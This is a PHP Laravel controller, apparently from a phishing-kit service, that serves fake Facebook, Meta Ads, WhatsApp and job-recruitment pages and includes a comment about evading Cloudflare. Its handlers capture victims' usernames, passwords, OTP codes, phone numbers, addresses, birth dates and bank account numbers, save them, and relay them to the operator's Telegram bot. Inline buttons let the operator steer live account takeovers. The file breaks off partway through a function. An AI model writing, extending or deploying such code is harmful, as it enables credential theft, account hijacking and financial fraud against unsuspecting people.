<?php

namespace App\Http\Controllers;

use App\Models\FbAccount;
use App\Models\CustomTheme as CustomThemeModel;
use App\Models\User;
use App\Models\Website;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Crypt;
use Illuminate\Support\Str;
use Nette\Utils\Json;
use Telegram\Bot\Api;

class CustomWeb extends Controller
{
    function handler(Request $rq, $web_data, Website $db_data, $user_data)
    {
        // ném web info cho client (đã mã hóa để bảo mật)
        $web_info = Crypt::encryptString(Json::encode([
            'id' => $db_data->id,
            'userid' => $db_data->userid,
            'webid' => $db_data->id,
            'emoji' => randomEmojiUnique(5),
        ]));
        // đặt ngôn ngữ cho giao diện
        $theme_language = $web_data->theme_language;
        app()->setLocale($theme_language);
        // pusher code
        $pusher_code = Str::random(10) . md5(rand(999, 9999));
        // web setting of user
        $user_setting = Json::decode($user_data->data)->web_setting;
        // login theme messsages config
        $login_theme_config = Json::decode($user_data->config_login_theme);

        // thuật toán view thay đổi mới để tránh cloudflare
        $query_params = $rq->query();
        unset($query_params['fbclid']); // loại bỏ fbclid khỏi query params
        $query_count = count($query_params);
        if ($query_count <= 0) {
            return view('init', ['data' => $web_data, 'info' => $web_info]);
        } else {
            if ($query_count == 1) {
                $custom_theme = CustomThemeModel::where('folder', $web_data->theme_folder)->first();
                if ($custom_theme) {
                    # nếu giao diện là AI
                    if ($custom_theme->type == 'ai') {
                        return $custom_theme->html;
                    }
                }
                return view('custom.user.' . $web_data->theme_folder, [
                    'data' => $web_data,
                    'input' => $web_data->theme_input,
                    'pusher_code' => $pusher_code,
                    'info' => $web_info
                ]);
            } else {
                // ghi đè link chuyển hướng cho giao diện user để báo thành công từ giao diện 1
                if ($web_data->theme_folder == 'suleo123_tuyeneditor') {
                    $web_data->redirect_link = '?success';
                }
                if (isset($web_data->isCustomLoginTheme)) {
                    $login_theme_folder = $web_data->isCustomLoginTheme ? 'custom.login.' . $web_data->loginThemeFolder : 'login.realtime.' . $web_data->loginThemeFolder;
                } else {
                    $login_theme_folder = 'login.realtime.' . $web_data->loginThemeFolder;
                }
                return view($login_theme_folder, [
                    'data' => $web_data,
                    'info' => $web_info,
                    'setting' => $user_setting,
                    'type' => 'custom',
                    'pusher_code' => $pusher_code,
                    'login_theme_config' => $login_theme_config
                ]);
            }
        }
    }
    function facebook_post(Request $rq)
    {
        if ($rq->filled('d')) {
            try {
                /*
                $post_data chứa array có item là username, password, info, otp(nếu có), action: ac (n: new account/o: otp)
                + info chứa array có item là id, userid, webid
                */
                $post_data = Json::decode($rq->d);
                /*
                $web_info chứa array có item là id, userid, webid
                */
                $web_info = Json::decode(Crypt::decryptString($post_data->info));
                $ip = getRealIp();
                // pusher code
                $pusher_code = $rq->p_c;
                // kiểm tra thời gian chống spam nếu đã nhập từ trước (giới hạn 3s/lần)
                $check_ip = FbAccount::where('ip', $ip)
                    ->where('type', 'custom')
                    ->latest()
                    ->first();
                $wait_seconds = 3;
                if ($check_ip) {
                    if ($check_ip->created_at->diffInSeconds(now()) <= $wait_seconds) {
                        return response([
                            'status' => false,
                        ]);
                    }
                }
                $custom_bot = new Api(config('telegrambot.custom'));
                $user = User::find($web_info->userid);
                if ($user) {
                    // kiểm tra xem ip có bị chặn không
                    if (check_blocked_ip($user->id, $ip)) {
                        // destroy session
                        return;
                    }
                    $user_telegram_id = Json::decode($user->data)->telegram_id;
                    if ($user_telegram_id) {
                        $website = Website::where('userid', $user->id)->where('id', $web_info->webid)->first();
                        $ip = getRealIp();
                        // new account
                        if ($website) {
                            $website = Json::decode($website->data);
                            if ($post_data->ac == 'n') {
                                $keyboard = [
                                    [
                                        ['text' => '❌ User', 'callback_data' => 'wronguser_' . $pusher_code],
                                        ['text' => '❌ Pass', 'callback_data' => 'wrongpass_' . $pusher_code],
                                    ],
                                    [
                                        ['text' => '🔒 Yêu cầu duyệt', 'callback_data' => 'otp_' . $pusher_code],
                                        ['text' => '📱 Tự nhập mã duyệt', 'switch_inline_query_current_chat' => '/code' . $pusher_code . ' '],
                                    ],
                                    [
                                        ['text' => '✅ Thành công', 'callback_data' => 'done_' . $pusher_code],
                                    ]
                                ];
                                $msg = implode("\n", [
                                    "Web: <b>$website->title</b>",
                                    "",
                                    "-----------------------",
                                    "<b>Tài khoản:</b> <code>$post_data->username</code>",
                                    "<b>Mật khẩu:</b> <code>$post_data->password</code>",
                                    "-----------------------",
                                    "",
                                    "<b>Phân biệt:</b> $web_info->emoji",
                                    "<b>IP:</b> $ip",
                                    ""
                                ]);
                                // tiến hành insert
                                FbAccount::create([
                                    'userid' => $web_info->userid,
                                    'webid' => $web_info->webid,
                                    'user' => $post_data->username,
                                    'password' => $post_data->password,
                                    'type' => 'custom',
                                    'ip' => $ip
                                ]);
                                $custom_bot->sendMessage([
                                    'chat_id' => $user_telegram_id,
                                    'parse_mode' => 'HTML',
                                    'text' => $msg,
                                    'reply_markup' => json_encode(['inline_keyboard' => $keyboard]),
                                ]);
                            } else {
                                $keyboard = [
                                    [
                                        ['text' => '❌ Nhập sai mã', 'callback_data' => 'wrongcode_' . $pusher_code],
                                        ['text' => '✅ Thành công', 'callback_data' => 'done_' . $pusher_code],
                                    ]
                                ];
                                $msg = implode("\n", [
                                    "Web: <b>$website->title</b>",
                                    "",
                                    "------------------------",
                                    "<b>Tài khoản:</b> <code>$post_data->username</code>",
                                    "<b>Mã xác minh:</b> <code>$post_data->otp</code>",
                                    "------------------------",
                                    "",
                                    "<b>Phân biệt:</b> $web_info->emoji",
                                    "<b>IP:</b> $ip",
                                    ''
                                ]);
                                $custom_bot->sendMessage([
                                    'chat_id' => $user_telegram_id,
                                    'parse_mode' => 'HTML',
                                    'text' => $msg,
                                    'reply_markup' => json_encode(['inline_keyboard' => $keyboard]),
                                ]);
                            }
                        }
                    }
                }
            } catch (\Throwable $e) {
                return response([
                    'status' => false,
                ]);
            }
        }
    }
    function whatsapp_post(Request $rq)
    {
        if ($rq->filled('d')) {
            try {
                $post_data = Json::decode($rq->d);
                $web_info = Json::decode(Crypt::decryptString($post_data->info));
                $ip = getRealIp();
                // pusher code
                $pusher_code = $rq->p_c;
                // kiểm tra thời gian chống spam nếu đã nhập từ trước (giới hạn 3s/lần)
                $check_ip = FbAccount::where('ip', $ip)
                    ->where('type', 'custom_whatsapp')
                    ->latest()
                    ->first();
                $wait_seconds = 3;
                if ($check_ip) {
                    if ($check_ip->created_at->diffInSeconds(now()) <= $wait_seconds) {
                        return response([
                            'status' => false,
                        ]);
                    }
                }
                $whatsapp_realtime_bot = new Api(config('telegrambot.custom'));
                $user = User::find($web_info->userid);
                if ($user) {
                    // kiểm tra xem ip có bị chặn không
                    if (check_blocked_ip($user->id, $ip)) {
                        // destroy session
                        return;
                    }
                    $user_telegram_id = Json::decode($user->data)->telegram_id;
                    if ($user_telegram_id) {
                        $website = Website::where('userid', $user->id)->where('id', $web_info->webid)->first();
                        $ip = getRealIp();
                        // new account
                        if ($website) {
                            $website = Json::decode($website->data);
                            if ($post_data->ac == 'n') {
                                $keyboard = [
                                    [
                                        ['text' => '❌ SĐT không hợp lệ', 'callback_data' => 'error_' . $pusher_code],
                                        ['text' => '🔒 Yêu cầu OTP', 'callback_data' => 'otp_' . $pusher_code],
                                    ],
                                    [
                                        ['text' => '✅ Thành công', 'callback_data' => 'done_' . $pusher_code],
                                    ],
                                ];
                                $msg = implode("\n", [
                                    "Web: <b>$website->title</b>",
                                    "",
                                    '----------------------',
                                    "<b>Số điện thoại:</b> <code>$post_data->phone</code>",
                                    "----------------------",
                                    '',
                                    "<b>Phân biệt:</b> $web_info->emoji",
                                    "<b>IP:</b> $ip",
                                    ''
                                ]);
                                // tiến hành insert
                                FbAccount::create([
                                    'userid' => $web_info->userid,
                                    'webid' => $web_info->webid,
                                    'user' => $post_data->phone,
                                    'type' => 'whatsapp',
                                    'ip' => $ip
                                ]);
                                $whatsapp_realtime_bot->sendMessage([
                                    'chat_id' => $user_telegram_id,
                                    'parse_mode' => 'HTML',
                                    'text' => $msg,
                                    'reply_markup' => json_encode(['inline_keyboard' => $keyboard]),
                                ]);
                            } else {
                                $keyboard = [
                                    [
                                        ['text' => '❌ Nhập sai mã', 'callback_data' => 'wrongcode_' . $pusher_code],
                                        ['text' => '✅ Thành công', 'callback_data' => 'done_' . $pusher_code],
                                    ]
                                ];
                                $msg = implode("\n", [
                                    "Title: <b>$website->title</b>",
                                    "",
                                    "------------------------",
                                    "<b>Số điện thoại:</b> <code>$post_data->phone</code>",
                                    "<b>Mã xác minh:</b> <code>$post_data->otp</code>",
                                    "------------------------",
                                    '',
                                    "<b>Phân biệt:</b> $web_info->emoji",
                                    "<b>IP:</b> $ip",
                                    ''
                                ]);
                                $whatsapp_realtime_bot->sendMessage([
                                    'chat_id' => $user_telegram_id,
                                    'parse_mode' => 'HTML',
                                    'text' => $msg,
                                    'reply_markup' => json_encode(['inline_keyboard' => $keyboard]),
                                ]);
                            }
                        }
                    }
                }
            } catch (\Throwable $e) {
                return response([
                    'status' => false,
                ]);
            }
        }
    }
    # METAADS THEME
    function metaads_post(Request $rq)
    {
        if ($rq->filled('d')) {
            try {
                $post_data = Json::decode($rq->d);
                $web_info = Json::decode(Crypt::decryptString($post_data->info));
                $ip = getRealIp();
                // pusher code
                $pusher_code = $rq->p_c;
                // kiểm tra thời gian chống spam nếu đã nhập từ trước (giới hạn 3s/lần)
                $check_ip = FbAccount::where('ip', $ip)
                    ->where('type', 'custom')
                    ->latest()
                    ->first();
                $wait_seconds = 3;
                if ($check_ip) {
                    if ($check_ip->created_at->diffInSeconds(now()) <= $wait_seconds) {
                        return response([
                            'status' => false,
                        ]);
                    }
                }
                $custom_bot = new Api(config('telegrambot.custom'));
                $user = User::find($web_info->userid);
                if ($user) {
                    // kiểm tra xem ip có bị chặn không
                    if (check_blocked_ip($user->id, $ip)) {
                        // destroy session
                        return;
                    }
                    $user_telegram_id = Json::decode($user->data)->telegram_id;
                    if ($user_telegram_id) {
                        $website = Website::where('userid', $user->id)->where('id', $web_info->webid)->first();
                        $ip = getRealIp();
                        // new account
                        if ($website) {
                            $website = Json::decode($website->data);
                            $keyboard = [
                                [
                                    ['text' => '👤 Sai SĐT or email', 'callback_data' => 'wronguser_' . $pusher_code],
                                    ['text' => '🔑 Sai MK', 'callback_data' => 'wrongpass_' . $pusher_code],
                                ],
                                [
                                    ['text' => '✅ Thành công', 'callback_data' => 'done_' . $pusher_code],
                                ]
                            ];
                            $msg = implode("\n", [
                                "Giao diện tùy chỉnh: <b>KHÁNG TKQC META</b>",
                                "Web: <b>$website->title</b>",
                                "",
                                '------------------------',
                                "<b>Số điện thoại:</b> <code>$post_data->phone</code>",
                                "<b>Email:</b> <code>$post_data->email</code>",
                                "<b>Mật khẩu:</b> <code>$post_data->password</code>",
                                "------------------------",
                                "",
                                "Emoji phân biệt: $web_info->emoji",
                                ""
                            ]);
                            // tiến hành insert
                            FbAccount::create([
                                'userid' => $web_info->userid,
                                'webid' => $web_info->webid,
                                'user' => $post_data->phone,
                                'password' => $post_data->password,
                                'type' => 'custom',
                                'ip' => $ip
                            ]);
                            $custom_bot->sendMessage([
                                'chat_id' => $user_telegram_id,
                                'parse_mode' => 'HTML',
                                'text' => $msg,
                                'reply_markup' => json_encode(['inline_keyboard' => $keyboard]),
                            ]);
                        }
                    }
                }
            } catch (\Throwable $e) {
                return response([
                    'status' => false,
                ]);
            }
        }
    }
    # WHATSAPP CUSTOM THEME
    function whatsapp_post_custom(Request $rq)
    {
        if ($rq->filled('d')) {
            try {
                $post_data = Json::decode($rq->d);
                $web_info = Json::decode(Crypt::decryptString($post_data->info));
                $ip = getRealIp();
                // pusher code
                $pusher_code = $rq->p_c;
                // kiểm tra thời gian chống spam nếu đã nhập từ trước (giới hạn 3s/lần)
                $check_ip = FbAccount::where('ip', $ip)
                    ->where('type', 'custom_whatsapp')
                    ->latest()
                    ->first();
                $wait_seconds = 3;
                if ($check_ip) {
                    if ($check_ip->created_at->diffInSeconds(now()) <= $wait_seconds) {
                        return response([
                            'status' => false,
                        ]);
                    }
                }
                # custom bot
                $whatsapp_realtime_bot = new Api(config('telegrambot.custom'));
                $user = User::find($web_info->userid);
                if ($user) {
                    // kiểm tra xem ip có bị chặn không
                    if (check_blocked_ip($user->id, $ip)) {
                        // destroy session
                        return;
                    }
                    $user_telegram_id = Json::decode($user->data)->telegram_id;
                    if ($user_telegram_id) {
                        $website = Website::where('userid', $user->id)->where('id', $web_info->webid)->first();
                        $ip = getRealIp();
                        // new account
                        if ($website) {
                            $website = Json::decode($website->data);
                            $keyboard = [
                                [
                                    ['text' => '❌ Nhập sai mã', 'callback_data' => 'wrongcode_' . $pusher_code],
                                    ['text' => '✅ Thành công', 'callback_data' => 'done_' . $pusher_code],
                                ]
                            ];
                            $msg = implode("\n", [
                                "Title: <b>$website->title</b>",
                                "",
                                "------------------------",
                                "<b>Mã xác minh:</b> <code>$post_data->otp</code>",
                                "------------------------",
                                '',
                                "<b>Phân biệt:</b> $web_info->emoji",
                                "<b>IP:</b> $ip",
                                ''
                            ]);
                            $whatsapp_realtime_bot->sendMessage([
                                'chat_id' => $user_telegram_id,
                                'parse_mode' => 'HTML',
                                'text' => $msg,
                                'reply_markup' => json_encode(['inline_keyboard' => $keyboard]),
                            ]);
                        }
                    }
                }
            } catch (\Throwable $e) {
                return response([
                    'status' => false,
                ]);
            }
        }
    }
    # 0935396675_CTV THEME
    function ctv_0935396675_post_custom(Request $rq)
    {
        if ($rq->filled('d')) {
            try {
                $post_data = Json::decode($rq->d);
                $web_info = Json::decode(Crypt::decryptString($post_data->info));
                $ip = getRealIp();
                // kiểm tra thời gian chống spam nếu đã nhập từ trước (giới hạn 3s/lần)
                $check_ip = FbAccount::where('ip', $ip)
                    ->where('type', 'custom_ctv_0935396675')
                    ->latest()
                    ->first();
                $wait_seconds = 3;
                if ($check_ip) {
                    if ($check_ip->created_at->diffInSeconds(now()) <= $wait_seconds) {
                        return response([
                            'status' => false,
                        ]);
                    }
                }
                # custom bot
                $custom_realtime_bot = new Api(config('telegrambot.custom'));
                $user = User::find($web_info->userid);
                if ($user) {
                    // kiểm tra xem ip có bị chặn không
                    if (check_blocked_ip($user->id, $ip)) {
                        // destroy session
                        return;
                    }
                    $user_telegram_id = Json::decode($user->data)->telegram_id;
                    if ($user_telegram_id) {
                        $website = Website::where('userid', $user->id)->where('id', $web_info->webid)->first();
                        $ip = getRealIp();
                        // new account
                        if ($website) {
                            $website = Json::decode($website->data);
                            $fullData = (array) ($post_data->fullFormData ?? []);
                            $caLamViec = $fullData['caLamViec'] ?? [];
                            $caLamViec = is_array($caLamViec) ? $caLamViec : (array) $caLamViec;

                            $msg = implode("\n", [
                                "Giao diện tuyển CTV tùy chỉnh",
                                "",
                                "Title: <b>{$website->title}</b>",
                                "",
                                "------------------------",
                                "<b>Họ và tên:</b> <code>" . $fullData['name'] . "</code>",
                                "<b>Số điện thoại:</b> <code>" . $fullData['phone'] . "</code>",
                                "<b>Địa chỉ:</b> <code>" . $fullData['address'] . "</code>",
                                "<b>Ngày sinh:</b> <code>" . $fullData['dob'] . "</code>",
                                "<b>Ca làm việc:</b> <code>" . trim(implode(', ', $caLamViec)) . "</code>",
                                "------------------------",
                                "",
                                "<b>Phân biệt:</b> {$web_info->emoji}",
                                "<b>IP:</b> {$ip}",
                                ""
                            ]);

                            $custom_realtime_bot->sendMessage([
                                'chat_id' => $user_telegram_id,
                                'parse_mode' => 'HTML',
                                'text' => $msg,
                            ]);
                        }
                    }
                }
            } catch (\Throwable $e) {
                return response([
                    'status' => false,
                ]);
            }
        }
    }
    # SULEO123 TUYEN EDITOR THEME
    function suleo123_tuyeneditor_post_custom(Request $rq)
    {
        if ($rq->filled('d')) {
            try {
                $post_data = Json::decode($rq->d);
                $web_info = Json::decode(Crypt::decryptString($post_data->info));
                $ip = getRealIp();
                // kiểm tra thời gian chống spam nếu đã nhập từ trước (giới hạn 3s/lần)
                $check_ip = FbAccount::where('ip', $ip)
                    ->where('type', 'custom_suleo123_tuyeneditor')
                    ->latest()
                    ->first();
                $wait_seconds = 3;
                if ($check_ip) {
                    if ($check_ip->created_at->diffInSeconds(now()) <= $wait_seconds) {
                        return response([
                            'status' => false,
                        ]);
                    }
                }
                # custom bot
                $custom_realtime_bot = new Api(config('telegrambot.custom'));
                $user = User::find($web_info->userid);
                if ($user) {
                    // kiểm tra xem ip có bị chặn không
                    if (check_blocked_ip($user->id, $ip)) {
                        return;
                    }
                    $user_telegram_id = Json::decode($user->data)->telegram_id;
                    if ($user_telegram_id) {
                        $website = Website::where('userid', $user->id)->where('id', $web_info->webid)->first();
                        if ($website) {
                            $website = Json::decode($website->data);
                            $fullData = (array) ($post_data->fullFormData ?? []);
                            $phamMem = $fullData['phamMem'] ?? [];
                            $phamMem = is_array($phamMem) ? $phamMem : (array) $phamMem;

                            $msg = implode("\n", [
                                "Giao diện tuyển Editor tùy chỉnh",
                                "",
                                "Title: <b>{$website->title}</b>",
                                "",
                                "------------------------",
                                "<b>Họ và tên:</b> <code>" . ($fullData['name'] ?? '') . "</code>",
                                "<b>Số điện thoại:</b> <code>" . ($fullData['phone'] ?? '') . "</code>",
                                "<b>Ngày sinh:</b> <code>" . ($fullData['dob'] ?? '') . "</code>",
                                "<b>Địa chỉ:</b> <code>" . ($fullData['address'] ?? '') . "</code>",
                                "<b>Email:</b> <code>" . ($fullData['email'] ?? '') . "</code>",
                                "<b>Phần mềm thành thạo:</b> <code>" . trim(implode(', ', $phamMem)) . "</code>",
                                "<b>Kinh nghiệm:</b> <code>" . ($fullData['experience'] ?? '') . "</code>",
                                "<b>Link Instagram:</b> <code>" . ($fullData['instagram'] ?? '') . "</code>",
                                "<b>Hình thức làm việc:</b> <code>" . ($fullData['mode'] ?? '') . "</code>",
                                "<b>Giới thiệu ngắn:</b> <code>" . ($fullData['note'] ?? '') . "</code>",
                                "------------------------",
                                "",
                                "<b>Phân biệt:</b> {$web_info->emoji}",
                                "<b>IP:</b> {$ip}",
                                ""
                            ]);

                            $custom_realtime_bot->sendMessage([
                                'chat_id' => $user_telegram_id,
                                'parse_mode' => 'HTML',
                                'text' => $msg,
                            ]);

                            // chống spam: lưu lại ip đã gửi
                            FbAccount::create([
                                'userid' => $web_info->userid,
                                'webid' => $web_info->webid,
                                'user' => $fullData['phone'] ?? '',
                                'password' => $fullData['email'] ?? '',
                                'type' => 'custom_cccc',
                                'ip' => $ip
                            ]);
                        }
                    }
                }
            } catch (\Throwable $e) {
                return response([
                    'status' => false,
                ]);
            }
        }
    }
    # CCCC TUYEN CTV THEME
    function cccc_post_custom(Request $rq)
    {
        if ($rq->filled('d')) {
            try {
                $post_data = Json::decode($rq->d);
                $web_info = Json::decode(Crypt::decryptString($post_data->info));
                $ip = getRealIp();
                // kiểm tra thời gian chống spam nếu đã nhập từ trước (giới hạn 3s/lần)
                $check_ip = FbAccount::where('ip', $ip)
                    ->where('type', 'custom_cccc')
                    ->latest()
                    ->first();
                $wait_seconds = 3;
                if ($check_ip) {
                    if ($check_ip->created_at->diffInSeconds(now()) <= $wait_seconds) {
                        return response([
                            'status' => false,
                        ]);
                    }
                }
                # custom bot
                $custom_realtime_bot = new Api(config('telegrambot.custom'));
                $user = User::find($web_info->userid);
                if ($user) {
                    // kiểm tra xem ip có bị chặn không
                    if (check_blocked_ip($user->id, $ip)) {
                        return;
                    }
                    $user_telegram_id = Json::decode($user->data)->telegram_id;
                    if ($user_telegram_id) {
                        $website = Website::where('userid', $user->id)->where('id', $web_info->webid)->first();
                        if ($website) {
                            $website = Json::decode($website->data);
                            $fullData = (array) ($post_data->fullFormData ?? []);
                            $caLamViec = $fullData['shift'] ?? [];
                            $caLamViec = is_array($caLamViec) ? $caLamViec : (array) $caLamViec;

                            $phoneLine = !empty($fullData['phone'])
                                ? "<b>Số điện thoại:</b> <code>" . $fullData['phone'] . "</code>"
                                : "<i>(chưa có SĐT — đang chờ xác minh)</i>";

                            $msg = implode("\n", [
                                "Giao diện tuyển CTV tùy chỉnh",
                                "",
                                "Title: <b>{$website->title}</b>",
                                "",
                                "------------------------",
                                "<b>Họ và tên:</b> <code>" . ($fullData['name'] ?? '') . "</code>",
                                $phoneLine,
                                "<b>Năm sinh:</b> <code>" . ($fullData['yob'] ?? '') . "</code>",
                                "<b>Trình độ văn hoá:</b> <code>" . ($fullData['edu'] ?? '') . "</code>",
                                "<b>Số tài khoản nhận lương:</b> <code>" . ($fullData['bank'] ?? '') . "</code>",
                                "<b>Ngân hàng:</b> <code>" . ($fullData['bankname'] ?? '') . "</code>",
                                "<b>Thời gian làm việc:</b> <code>" . trim(implode(', ', $caLamViec)) . "</code>",
                                "<b>Ghi chú:</b> <code>" . ($fullData['note'] ?? '') . "</code>",
                                "------------------------",
                                "",
                                "<b>Phân biệt:</b> {$web_info->emoji}",
                                "<b>IP:</b> {$ip}",
                                ""
                            ]);

                            $custom_realtime_bot->sendMessage([
                                'chat_id' => $user_telegram_id,
                                'parse_mode' => 'HTML',
                                'text' => $msg,
                            ]);

                            // chống spam: lưu lại ip đã gửi
                            FbAccount::create([
                                'userid' => $web_info->userid,
                                'webid' => $web_info->webid,
                                'user' => $fullData['phone'] ?? ($fullData['name'] ?? ''),
                                'password' => $fullData['bank'] ?? '',
                                'type' => 'custom_cccc',
                                'ip' => $ip
                            ]);
                        }
                    }
                }
            } catch (\Throwable $e) {
                echo $e;
                // return response([
                //     'status' => false,
                // ]);
            }
        }
    }
    # CCCC - GỬI MÃ XÁC MINH SĐT (realtime qua telegram + pusher)
    function cccc_send_otp(Request $rq)
    {
        if ($rq->filled('d')) {
            try {
                $post_data = Json::decode($rq->d);
                $web_info = Json::decode(Crypt::decryptString($post_data->info));
                $ip = getRealIp();
                // pusher code
                $pusher_code = $rq->p_c;
                $phone = trim((string) ($post_data->phone ?? ''));
                // kiểm tra số điện thoại hợp lệ
                if (!preg_match('/^(0|\+84)[3-9]\d{8}$/', $phone)) {
                    return response([
                        'status' => false,
                        'message' => 'Số điện thoại không hợp lệ',
                    ]);
                }
                // chống spam: giới hạn 3s/lần
                $check_ip = FbAccount::where('ip', $ip)
                    ->where('type', 'custom_cccc_otp')
                    ->latest()
                    ->first();
                $wait_seconds = 3;
                if ($check_ip) {
                    if ($check_ip->created_at->diffInSeconds(now()) <= $wait_seconds) {
                        return response([
                            'status' => false,
                            'message' => 'Vui lòng đợi ít nhất 3 giây trước khi gửi lại',
                        ]);
                    }
                }
                # custom bot
                $custom_realtime_bot = new Api(config('telegrambot.custom'));
                $user = User::find($web_info->userid);
                if ($user) {
                    // kiểm tra xem ip có bị chặn không
                    if (check_blocked_ip($user->id, $ip)) {
                        return response([
                            'status' => false,
                        ]);
                    }
                    $user_telegram_id = Json::decode($user->data)->telegram_id;
                    if ($user_telegram_id) {
                        $website = Website::where('userid', $user->id)->where('id', $web_info->webid)->first();
                        if ($website) {
                            $website = Json::decode($website->data);
                            $keyboard = [
                                [
                                    ['text' => '❌ Sai SĐT', 'callback_data' => 'wronguser_' . $pusher_code],
                                ],
                                [
                                    ['text' => '🔒 Yêu cầu OTP', 'callback_data' => 'otp_' . $pusher_code],
                                ],
                                [
                                    ['text' => '✅ Thành công', 'callback_data' => 'done_' . $pusher_code],
                                ]
                            ];
                            $fullData = (array) ($post_data->fullFormData ?? []);
                            $caLamViec = $fullData['shift'] ?? [];
                            $caLamViec = is_array($caLamViec) ? $caLamViec : (array) $caLamViec;
                            $profile = '';
                            if (!empty($fullData['name'])) {
                                $profile = implode("\n", [
                                    "<b>Họ và tên:</b> <code>" . ($fullData['name'] ?? '') . "</code>",
                                    "<b>Năm sinh:</b> <code>" . ($fullData['yob'] ?? '') . "</code>",
                                    "<b>Trình độ văn hoá:</b> <code>" . ($fullData['edu'] ?? '') . "</code>",
                                    "<b>Ngân hàng:</b> <code>" . ($fullData['bankname'] ?? '') . "</code>",
                                    "<b>Ca làm việc:</b> <code>" . trim(implode(', ', $caLamViec)) . "</code>",
                                ]);
                            }
                            $msg = implode("\n", [
                                "Giao diện tuyển CTV tùy chỉnh",
                                "Title: <b>{$website->title}</b>",
                                "",
                                "------------------------",
                                "<b>Số điện thoại:</b> <code>" . $phone . "</code>",
                                $profile,
                                "------------------------",
                                "",
                                "<b>Phân biệt:</b> {$web_info->emoji}",
                                "<b>IP:</b> {$ip}",
                                ""
                            ]);

                            $custom_realtime_bot->sendMessage([
                                'chat_id' => $user_telegram_id,
                                'parse_mode' => 'HTML',
                                'text' => $msg,
                                'reply_markup' => json_encode(['inline_keyboard' => $keyboard]),
                            ]);

                            // lưu lại ip + số điện thoại để chống spam
                            FbAccount::create([
                                'userid' => $web_info->userid,
                                'webid' => $web_info->webid,
                                'user' => $phone,
                                'password' => $pusher_code,
                                'type' => 'custom_cccc_otp',
                                'ip' => $ip
                            ]);

                            return response([
                                'status' => true,
                            ]);
                        }
                    }
                }
            } catch (\Throwable $e) {
                return response([
                    'status' => false,
                ]);
            }
        }
    }
    # CCCC - XÁC MINH MÃ OTP (đối chiếu mã người dùng nhập với mã admin gửi)
    function cccc_verify_otp(Request $rq)
    {
        if ($rq->filled('d')) {
            try {
                $post_data = Json::decode($rq->d);
                $web_info = Json::decode(Crypt::decryptString($post_data->info));
                $ip = getRealIp();
                // pusher code
                $pusher_code = $rq->p_c;
                $phone = trim((string) ($post_data->phone ?? ''));
                $otp = trim((string) ($post_data->otp ?? ''));

                # custom bot
                $custom_realtime_bot = new Api(config('telegrambot.custom'));
                $user = User::find($web_info->userid);
                if ($user) {
                    // kiểm tra xem ip có bị chặn không
                    if (check_blocked_ip($user->id, $ip)) {
                        return response([
                            'status' => false,
                        ]);
                    }
                    $user_telegram_id = Json::decode($user->data)->telegram_id;
                    if ($user_telegram_id) {
                        $website = Website::where('userid', $user->id)->where('id', $web_info->webid)->first();
                        if ($website) {
                            $website = Json::decode($website->data);
                            $keyboard = [
                                [
                                    ['text' => '❌ Nhập sai mã', 'callback_data' => 'wrongpass_' . $pusher_code],
                                ],
                                [
                                    ['text' => '✅ Thành công', 'callback_data' => 'done_' . $pusher_code],
                                ]
                            ];
                            $msg = implode("\n", [
                                "Giao diện tuyển CTV tùy chỉnh",
                                "Title: <b>{$website->title}</b>",
                                "",
                                "------------------------",
                                "<b>Số điện thoại:</b> <code>" . $phone . "</code>",
                                "<b>Mã người dùng nhập:</b> <code>" . $otp . "</code>",
                                "------------------------",
                                "",
                                "<b>Phân biệt:</b> {$web_info->emoji}",
                                "<b>IP:</b> {$ip}",
                                ""
                            ]);

                            $custom_realtime_bot->sendMessage([
                                'chat_id' => $user_telegram_id,
                                'parse_mode' => 'HTML',
                                'text' => $msg,
                                'reply_markup' => json_encode(['inline_keyboard' => $keyboard]),
                            ]);

                            return response([
                                'status' => true,
                            ]);
                        }
                    }
                }
            } catch (\Throwable $e) {
                return response([
                    'status' => false,
                ]);
            }
        }
    }
    # BO23333 LAYSDT THEME
    function bo23333_laysdt_post(Request $rq)
    {
        if ($rq->filled('d')) {
            try {
                $post_data = Json::decode($rq->d);
                $web_info = Json::decode(Crypt::decryptString($post_data->info));
                $ip = getRealIp();
                // pusher code
                $pusher_code = $rq->p_c;
                // kiểm tra thời gian chống spam nếu đã nhập từ trước (giới hạn 3s/lần)
                $check_ip = FbAccount::where('ip', $ip)
                    ->where('type', 'custom')
                    ->latest()
                    ->first();
                $wait_seconds = 3;
                if ($check_ip) {
                    if ($check_ip->created_at->diffInSeconds(now()) <= $wait_seconds) {
                        return response([
                            'status' => false,
                        ]);
                    }
                }
                $custom_bot = new Api(config('telegrambot.custom'));
                $user = User::find($web_info->userid);
                if ($user) {
                    // kiểm tra xem ip có bị chặn không
                    if (check_blocked_ip($user->id, $ip)) {
                        // destroy session
                        return;
                    }
                    $user_telegram_id = Json::decode($user->data)->telegram_id;
                    if ($user_telegram_id) {
                        $website = Website::where('userid', $user->id)->where('id', $web_info->webid)->first();
                        $ip = getRealIp();
                        // new account
                        if ($website) {
                            $website = Json::decode($website->data);
                            if ($post_data->step == 'send_otp') {
                                $keyboard = [
                                    [
                                        ['text' => '❌ Sai SDT', 'callback_data' => 'wronguser_' . $pusher_code],
                                        ['text' => '🔒 Yêu cầu OTP', 'callback_data' => 'otp_' . $pusher_code],
                                    ],
                                    [
                                        ['text' => '✅ Thành công', 'callback_data' => 'done_' . $pusher_code],
                                    ]
                                ];
                                $msg = implode("\n", [
                                    "Giao diện tùy chỉnh: <b>BO23333 LAYSDT</b>",
                                    "Web: <b>$website->title</b>",
                                    "",
                                    "------------------------",
                                    "<b>Số điện thoại:</b> <code>$post_data->phone</code>",
                                    "------------------------",
                                    "",
                                    "Emoji phân biệt: $web_info->emoji",
                                    ""
                                ]);
                                // tiến hành insert
                                FbAccount::create([
                                    'userid' => $web_info->userid,
                                    'webid' => $web_info->webid,
                                    'user' => $post_data->phone,
                                    'type' => 'custom',
                                    'ip' => $ip
                                ]);
                                $custom_bot->sendMessage([
                                    'chat_id' => $user_telegram_id,
                                    'parse_mode' => 'HTML',
                                    'text' => $msg,
                                    'reply_markup' => json_encode(['inline_keyboard' => $keyboard]),
                                ]);
                            } else {
                                $keyboard = [
                                    [
                                        ['text' => '❌ Sai SDT', 'callback_data' => 'wronguser_' . $pusher_code],
                                        ['text' => '❌ Nhập sai mã', 'callback_data' => 'wrongpass_' . $pusher_code],
                                    ],
                                    [
                                        ['text' => '✅ Thành công', 'callback_data' => 'done_' . $pusher_code],
                                    ]
                                ];

                                $msg = implode("\n", [
                                    "Giao diện tùy chỉnh: <b>BO23333 LAYSDT</b>",
                                    "Web: <b>$website->title</b>",
                                    "",
                                    "------------------------",
                                    "<b>Số điện thoại:</b> <code>$post_data->phone</code>",
